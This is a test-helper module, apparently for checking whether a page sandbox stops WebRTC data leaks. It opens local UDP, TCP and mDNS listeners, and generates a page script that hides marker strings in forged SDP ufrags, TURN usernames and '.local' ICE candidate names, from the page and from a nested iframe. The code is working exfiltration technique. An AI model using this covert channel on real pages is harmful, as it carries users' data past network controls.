/**
 * Test only: a script that tries to carry data out of a page over WebRTC, and listeners on this machine that hear it.
 */
const { createSocket } = require('node:dgram');
const { once } = require('node:events');
const { createServer } = require('node:net');
const { networkInterfaces } = require('node:os');

const MDNS = { port: 5353, group: '224.0.0.251' };
const addresses = () => {
  const lan = Object.values(networkInterfaces()).flat().find(({ family, internal }) => family === 'IPv4' && !internal);
  return ['127.0.0.1', ...(lan ? [lan.address] : [])];
};

/** `heard` gets "<way> <mark>" for each mark that arrives, where a mark is SECRET and what follows it */
async function openListeners() {
  const heard = new Set();
  const hear = (way) => (bytes) => {
    for (const [mark] of bytes.toString('latin1').matchAll(/SECRET[A-Z]+/gi)) heard.add(`${way} ${mark.toUpperCase()}`);
  };
  const udp = createSocket('udp4').on('message', hear('udp'));
  udp.bind(0, '0.0.0.0');
  const mdns = createSocket({ type: 'udp4', reuseAddr: true }).on('message', hear('mdns'));
  mdns.bind(MDNS.port);
  const sockets = new Set();
  const tcp = createServer((socket) => {
    sockets.add(socket);
    // A page that is closed resets its connections
    socket.on('error', () => {}).on('data', hear('tcp'));
  }).listen(0, '0.0.0.0');
  await Promise.all([once(udp, 'listening'), once(mdns, 'listening'), once(tcp, 'listening')]);
  // On the network the system prefers, which need not be the first in its list. Without any there is nothing to hear
  if (addresses().length > 1) mdns.addMembership(MDNS.group);
  return {
    heard,
    ports: { udp: udp.address().port, tcp: tcp.address().port },
    close() {
      udp.close();
      mdns.close();
      tcp.close();
      for (const socket of sockets) socket.destroy();
    },
  };
}

/** Runs inside the page: data in the ufrag of an answer, in the user name of a relay, and in the names of both */
async function leak(mark, hosts, ports) {
  const relays = hosts.flatMap((host) => [`turn:${host}:${ports.udp}?transport=udp`, `turn:${host}:${ports.tcp}?transport=tcp`]);
  const link = new RTCPeerConnection({
    iceServers: [...relays, `turn:${mark}RELAY.local:9999?transport=tcp`].map((urls) => ({ urls, username: `${mark}USER`, credential: 'x' })),
  });
  link.createDataChannel('x');
  const offer = await link.createOffer();
  await link.setLocalDescription(offer);
  const sdp = offer.sdp
    .replace(/a=ice-ufrag:.*/, `a=ice-ufrag:${mark}UFRAG`)
    .replace(/a=ice-pwd:.*/, 'a=ice-pwd:0123456789012345678901234567')
    .replace('a=setup:actpass', 'a=setup:active');
  await link.setRemoteDescription({ type: 'answer', sdp });
  const candidates = [
    ...hosts.map((host) => `candidate:1 1 udp 2122260223 ${host} ${ports.udp} typ host`),
    ...hosts.map((host) => `candidate:2 1 tcp 1518280447 ${host} ${ports.tcp} typ host tcptype passive`),
    `candidate:3 1 udp 2122260222 ${mark}CANDIDATE.local 9999 typ host`,
  ];
  for (const candidate of candidates) await link.addIceCandidate({ candidate, sdpMid: '0' });
}

/** sounds.js that leaks from its own page and from a frame inside it, and ends `waitMs` after both have started */
function leakScript(ports, waitMs) {
  const call = (mark) => `(${leak})(${JSON.stringify([mark, addresses(), ports]).slice(1, -1)})`;
  const inner = `<script>${call('SECRETNESTED')}.then(() => parent.postMessage('leaked', '*'))</script>`;
  return `
    const nested = new Promise((done) => addEventListener('message', (event) => done(event.data)));
    const frame = document.createElement('iframe');
    frame.srcdoc = ${JSON.stringify(inner).replace(/<\//g, '<\\/')};
    document.documentElement.append(frame);
    await ${call('SECRETTOP')};
    console.log(await nested);
    await new Promise((done) => setTimeout(done, ${waitMs}));`;
}

module.exports = { leakScript, openListeners };
